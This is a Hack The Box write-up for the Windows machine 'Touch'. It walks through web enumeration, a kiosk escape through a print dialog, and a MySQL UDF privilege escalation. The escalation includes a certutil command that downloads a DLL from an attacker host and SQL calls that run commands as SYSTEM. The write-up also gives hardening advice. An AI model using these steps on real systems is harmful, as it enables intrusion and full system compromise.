# Touch — Easy | HTB Writeup

## Overview

This machine is a Windows target that chains together web enumeration, credential discovery, a kiosk/browser escape, and a privilege escalation via MySQL User-Defined Functions (UDF). The privilege escalation is a textbook example of what happens when a high-privilege service (running as SYSTEM) exposes write access to its plugin directory to all authenticated users.

---

## 1. Reconnaissance — Nmap

```
nmap -sC -sV -oN touch.nmap <TARGET_IP>
```

![[Pasted image 20261005005016.png]]

Key open ports:

| Port     | Service                               | Notes                         |
| -------- | ------------------------------------- | ----------------------------- |
| 135/tcp  | Microsoft RPC Endpoint Mapper (EPMAP) | Standard on Windows           |
| 3389/tcp | RDP (Remote Desktop Protocol)         | Remote desktop access         |
| 5985/tcp | WinRM (Windows Remote Management)     | PowerShell remoting over HTTP |
| 8443/tcp | HTTP                                  | Web application               |

### Why these ports matter

**Port 135 — RPC Endpoint Mapper**  
Windows uses Remote Procedure Call (RPC) extensively for inter-process communication between networked machines. Port 135 acts as a directory: when a client wants to talk to a specific RPC service, it first queries port 135 to get the actual dynamic port that service is listening on. Seeing it open simply confirms this is a Windows machine.

**Port 3389 — RDP**  
Remote Desktop Protocol is Microsoft's proprietary display protocol for graphical remote sessions. It's a direct path to an interactive Windows desktop if you have credentials. This port being open is a strong hint that valid credentials found anywhere on the machine are likely usable for a full interactive session.

**Port 5985 — WinRM**  
Windows Remote Management is the Microsoft implementation of WS-Management, a SOAP-based protocol for remote management. From an attacker's perspective, this means `evil-winrm` or PowerShell's `Enter-PSSession` can give you a shell with valid credentials. Port 5985 is HTTP; port 5986 is HTTPS. Tools like `crackmapexec` and `evil-winrm` target this port specifically for lateral movement.

---

## 2. Web Application Enumeration

![[Pasted image 20261005013123.png]]

The HTTP service on port 80 presents what appears to be a device management panel — a "Nexion DeviceHub DH-100" interface.

The first step is directory and endpoint fuzzing to discover hidden API routes:

```bash
ffuf -u http://<TARGET_IP>/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/api/api-endpoints.txt
# or
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

This surfaces `/api/status`, which responds with:

```json
{
  "device": "Nexion DeviceHub DH-100",
  "serial": "NX-DH-2024-B7042",
  "firmware": "1.4.2",
  "status": "online",
  "uptime": 27035
}
```

### Why this matters

The serial number `NX-DH-2024-B7042` looks like a badge/device identifier. Web applications often use serial numbers or device IDs as default passwords, API keys, or login tokens — particularly in IoT or industrial device management software. This is a direct consequence of lazy defaults in embedded and device-management software, where unique-per-device identifiers are used as "personalized" credentials that avoid sharing a single universal default password.

We log in using this serial number as a badge number, which grants us access.

---

## 3. Credential Discovery

![[Pasted image 20261012142503.png]]

Inside the application we find credentials — likely for RDP:

```
Jenny Crawford / KS7X2M
```

![[Pasted image 20261012143027.png]]

These credentials also appear in context from a previous machine in the chain ("Layover"), confirming they are reused across the scenario.

**Credential reuse** is one of the most common real-world attack vectors. Passwords found in one context (a web app, a database, a document) should always be tested against every other service exposed on the target — SSH, RDP, WinRM, SMB, databases.

---

## 4. Kiosk Escape — The Print-to-PDF Trick

![[Pasted image 20261012143728.png]]

Inside the web application, an action (turning off the passport scanner) triggers an error that redirects us to a browser running in what is essentially a **kiosk mode** — a restricted browser session that prevents the user from navigating elsewhere.

![[Pasted image 20261012143714.png]]

### The escape technique

Kiosk browsers restrict URL navigation but often do not restrict browser dialogs. The trick:

1. Trigger the browser's **print dialog** (`Ctrl+P` or right-click → Print).
2. Choose **Save as PDF**.
3. A native Windows **file save dialog** appears — this is a standard Explorer dialog, not the browser's restricted UI.
4. In the file path/location bar of the file dialog, type `powershell` and press Enter.

Windows interprets this as a `ShellExecute` call and launches PowerShell.

### Why this works

The kiosk restriction lives entirely within the browser's rendering engine and extension APIs. The **file save dialog** is spawned by the Windows shell (`explorer.exe`) as a separate process — it is completely outside the browser's sandbox. Windows Explorer file dialogs have always allowed typing executable names or UNC paths in the address bar as a shortcut. This is by design for normal users, but it becomes an escape hatch in locked-down environments.

This technique generalizes: any dialog that calls the Windows shell file picker (save dialogs, open dialogs, "attach file" prompts) can potentially be abused the same way.

![[Pasted image 20261012144233.png]]

---

## 5. Flag 1 — User Flag

![[Pasted image 20261012144320.png]]

With the kiosk-spawned PowerShell and the credentials `Jenny Crawford / KS7X2M`, we gain access and find the user flag.

---

## 6. Privilege Escalation — MySQL UDF DLL Injection

This is the most technically rich part of the machine.

### 6a. Discovering MySQL

With a limited shell, we enumerate running services and installed software:

```powershell
Get-Service | Where-Object {$_.Status -eq "Running"}
Get-Process
netstat -ano
```

![[Pasted image 20261012155414.png]]

MySQL is running locally. This alone is interesting because:

- MySQL often runs as a high-privilege account on Windows (`NT AUTHORITY\SYSTEM` or a dedicated service account).
- If we can execute SQL, and MySQL has a plugin directory we can write to, we can load a **User-Defined Function (UDF) DLL** and achieve code execution as the MySQL service account.

### 6b. Getting MySQL Credentials

![[Pasted image 20261012172829.png]]

We find MySQL credentials stored somewhere accessible to our current user (configuration files, application source code, environment variables, etc.):

```
root / HTB@irw4ys_DB!2026
```

![[Pasted image 20261012230952.png]]

This is a common finding: application code or config files frequently store database credentials in cleartext.

Along the way, we also found a `htb_staff.ibd` file (a MySQL InnoDB tablespace file). We attempted to extract its schema with `ibd2sdi`:

```bash
/tmp/mysql-8.0.40-linux-glibc2.28-x86_64/bin/ibd2sdi ~/received_file.bin
```

Nothing useful came of it — the credentials were found elsewhere. But knowing about `.ibd` files is worth noting: InnoDB stores each table's data in a `.ibd` file, and `ibd2sdi` can extract the table schema (column names, types) from it even without a running MySQL instance. In other scenarios this technique can recover sensitive schema information offline.

### 6c. Checking the Plugin Directory ACL — Windows ACLs and `icacls`

![[Pasted image 20261012231458.png]]

Before we can load a UDF, we need to drop a DLL into MySQL's plugin directory (`C:\MySQL\lib\plugin\`). This requires write permission.

We check with `icacls`:

```batch
icacls "C:\MySQL\lib\plugin"
```

**What is `icacls`?**

`icacls` (Integrity Control Access Control Lists) is the Windows command-line tool for viewing and modifying **Access Control Lists (ACLs)** on files and directories.

**What is a Windows ACL?**

Every securable object on Windows (files, directories, registry keys, processes, named pipes…) has a **Security Descriptor** attached to it. This descriptor contains two lists:

- **DACL (Discretionary Access Control List)** — defines *who* can do *what* with the object. Each entry in the list is an **ACE (Access Control Entry)**, specifying a principal (user or group) and a set of allowed or denied permissions.
- **SACL (System Access Control List)** — defines auditing rules (which accesses get logged to the Security Event Log). Normal users cannot modify the SACL; only administrators with `SeSecurityPrivilege` can.

A simplified view of how Windows resolves access:

1. The requesting process has a **token** listing its user SID and all group SIDs.
2. Windows walks the DACL of the target object **top to bottom**.
3. The first ACE whose SID matches something in the token and whose access mask covers the requested access either grants or denies it.
4. **Explicit DENY ACEs are placed first** by convention (though this is not enforced by the OS — order matters).
5. If no ACE matches, access is **denied by default** (implicit deny).

**Reading `icacls` output:**

```
C:\MySQL\lib\plugin  BUILTIN\Administrators:(OI)(CI)(F)
                     NT AUTHORITY\SYSTEM:(OI)(CI)(F)
                     BUILTIN\Users:(OI)(CI)(M)
```

Key permission flags:

| Flag | Meaning |
|------|---------|
| `F`  | Full control |
| `M`  | Modify (read, write, delete, execute — but not change permissions) |
| `RX` | Read and execute |
| `R`  | Read only |
| `W`  | Write only |
| `(OI)` | Object Inherit — the ACE is inherited by files inside the directory |
| `(CI)` | Container Inherit — the ACE is inherited by subdirectories |
| `(I)` | This ACE was inherited from a parent |

The critical finding: **`BUILTIN\Users:(OI)(CI)(M)`** — any authenticated user (Jenny Crawford is a member of `Users`) has **Modify** rights on the plugin directory. This means any logged-in user can create, overwrite, and delete files there, including DLLs.

This is a massive misconfiguration. The correct ACL for a MySQL plugin directory should restrict writes to the MySQL service account and local administrators only. To fix it:

```batch
icacls "C:\MySQL\lib\plugin" /remove "BUILTIN\Users" /t
icacls "C:\MySQL\lib\plugin" /grant "NT SERVICE\MySQL:(OI)(CI)(RX)" /t
```

### 6d. What is a UDF (User-Defined Function)?

MySQL supports extending its SQL dialect with custom functions written in C/C++ and compiled as shared libraries (`.so` on Linux, `.dll` on Windows). These are called **User-Defined Functions (UDFs)**.

A UDF DLL must export specific symbols that MySQL's plugin loader looks for:

- `<funcname>_init()` — optional initialization function called once per query.
- `<funcname>()` — the actual function body, called for each row.
- `<funcname>_deinit()` — optional cleanup.

The UDF we use is **`lib_mysqludf_sys`**, a well-known open-source UDF library designed for system interaction. It exports:

- `sys_exec(command)` — executes a shell command, returns the exit code (integer).
- `sys_eval(command)` — executes a command and returns stdout as a string. More useful for data exfiltration directly within SQL queries.

**Why is this dangerous?** MySQL's query executor calls UDF functions in the same process and thread as `mysqld.exe`. If `mysqld.exe` runs as `NT AUTHORITY\SYSTEM`, the C function in your DLL also runs as SYSTEM — there is no privilege boundary between SQL and native code within the server process.

### 6e. Preparing the UDF DLL

SQLMap ships with `lib_mysqludf_sys.dll` in a "cloaked" (obfuscated/encoded) form to evade AV detection. We decode it with SQLMap's `cloak.py`:

```bash
python3 /opt/sqlmap/extra/cloak/cloak.py -d \
  -i /opt/sqlmap/data/udf/mysql/windows/64/lib_mysqludf_sys.dll_ \
  -o lib_mysqludf_sys_64.dll
```

- `-d` = decode (reverse the cloaking)
- `-i` = input (the cloaked `.dll_` file)
- `-o` = output (the usable `.dll`)

The `_` extension on the source file is SQLMap's convention for cloaked payloads.

**Architecture note:** We use the `windows/64/` version because `mysqld.exe` is a 64-bit process on this target. A 32-bit DLL cannot be loaded into a 64-bit process — `LoadLibrary()` would fail with `ERROR_BAD_EXE_FORMAT`. Always match the DLL architecture to the server process architecture.

### 6f. Transferring the DLL — `certutil`

We serve the DLL from our attack machine:

```bash
python3 -m http.server 80
```

On the target, we use `certutil` to download it:

```batch
certutil -urlcache -split -f http://10.10.15.101/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```

![[Pasted image 20261012234550.png]]

**What is `certutil`?**  
`certutil.exe` is a Windows built-in tool for certificate management. The `-urlcache -split -f` flags repurpose it as a file downloader — a classic **living-off-the-land (LotL)** technique. Because `certutil` is a signed Microsoft binary, it is trusted by default and historically overlooked by endpoint defenses. Modern EDR solutions do flag this usage pattern, but it works on unmonitored targets.

Alternative file transfer methods: PowerShell `Invoke-WebRequest`, `bitsadmin`, `curl` (available on modern Windows), SMB share.

### 6g. Registering the UDF

```batch
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys_64.dll';"
```

**What happens under the hood:**

1. **MySQL reads `SONAME 'lib_mysqludf_sys_64.dll'`** and resolves the full path as `<plugin_dir>\lib_mysqludf_sys_64.dll` (`C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll`).
2. **MySQL calls `LoadLibrary()`** — the Windows API that maps a DLL into the calling process's virtual address space and runs its `DllMain` entry point. Since `mysqld.exe` is running as SYSTEM, this DLL is now loaded inside a SYSTEM process.
3. **MySQL calls `GetProcAddress("sys_exec")`** to locate the exported function symbol in the loaded DLL.
4. **MySQL inserts a row into `mysql.func`** — the system table that persists UDF registrations across server restarts. The record stores the function name, return type, and the DLL filename.
5. From this point, any SQL statement invoking `sys_exec(...)` dispatches directly to the native C function inside the DLL.

The registration persists across MySQL restarts. To remove it:

```sql
DROP FUNCTION sys_exec;
```

### 6h. Confirming SYSTEM Execution

![[Pasted image 20261012235309.png]]

```batch
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT sys_exec('whoami > C:\\Windows\\Temp\\whoami.txt');"
type C:\Windows\Temp\whoami.txt
```

Output: `nt authority\system` — arbitrary commands executing as the highest-privilege account on the machine.

### 6i. Reading the Root Flag

![[Pasted image 20261012235857.png]]

```batch
C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT sys_eval('type C:\\Users\\Administrator\\Desktop\\root.txt');"
```

`sys_eval` is more useful here because it captures and returns stdout directly as a SQL string, rather than requiring us to write to a file and read it separately.

---

## 7. Attack Chain Summary

```
Web enum → /api/status serial leak
    ↓
Serial → badge login → web app
    ↓
Credentials: Jenny Crawford / KS7X2M
    ↓
Kiosk browser → Print dialog → file save dialog → PowerShell
    ↓
User flag
    ↓
MySQL service discovery → credentials in config
    ↓
ACL check: BUILTIN\Users has (M) on plugin dir
    ↓
UDF DLL (lib_mysqludf_sys) → certutil transfer → CREATE FUNCTION
    ↓
sys_exec / sys_eval → NT AUTHORITY\SYSTEM
    ↓
Root flag
```

---

## 8. Key Takeaways

**ACL misconfigurations are silent.** Nothing breaks when `Users` has Modify on a service's plugin directory — it just means any authenticated user can inject code into a SYSTEM process. Auditing ACLs on service directories (`icacls /T`) should be part of every hardening checklist.

**High-privilege services should run as least-privilege accounts.** MySQL does not need to run as `NT AUTHORITY\SYSTEM`. A dedicated, locked-down service account (`NT SERVICE\MySQL`) with only the permissions it needs would contain any UDF exploitation to that service account's privilege level, not SYSTEM.

**UDFs are intentional functionality used as a weapon.** `CREATE FUNCTION ... SONAME` is a legitimate MySQL feature for extending the query language. The attack works because two conditions are met simultaneously: write access to the plugin directory AND the ability to execute SQL. Remove either condition and the attack fails.

**Kiosk escapes via shell dialogs are a persistent class of vulnerability.** Any application that opens a native Windows file dialog provides a potential escape. Mitigations include AppLocker/WDAC policies that restrict what executables can be launched.

**Living-off-the-land binaries (LOLBins) like `certutil` are double-edged.** They exist on every Windows installation and are trusted by the OS. Defenders should monitor for unusual usage of LOLBins (e.g., `certutil` making outbound HTTP requests) using process creation and network telemetry.
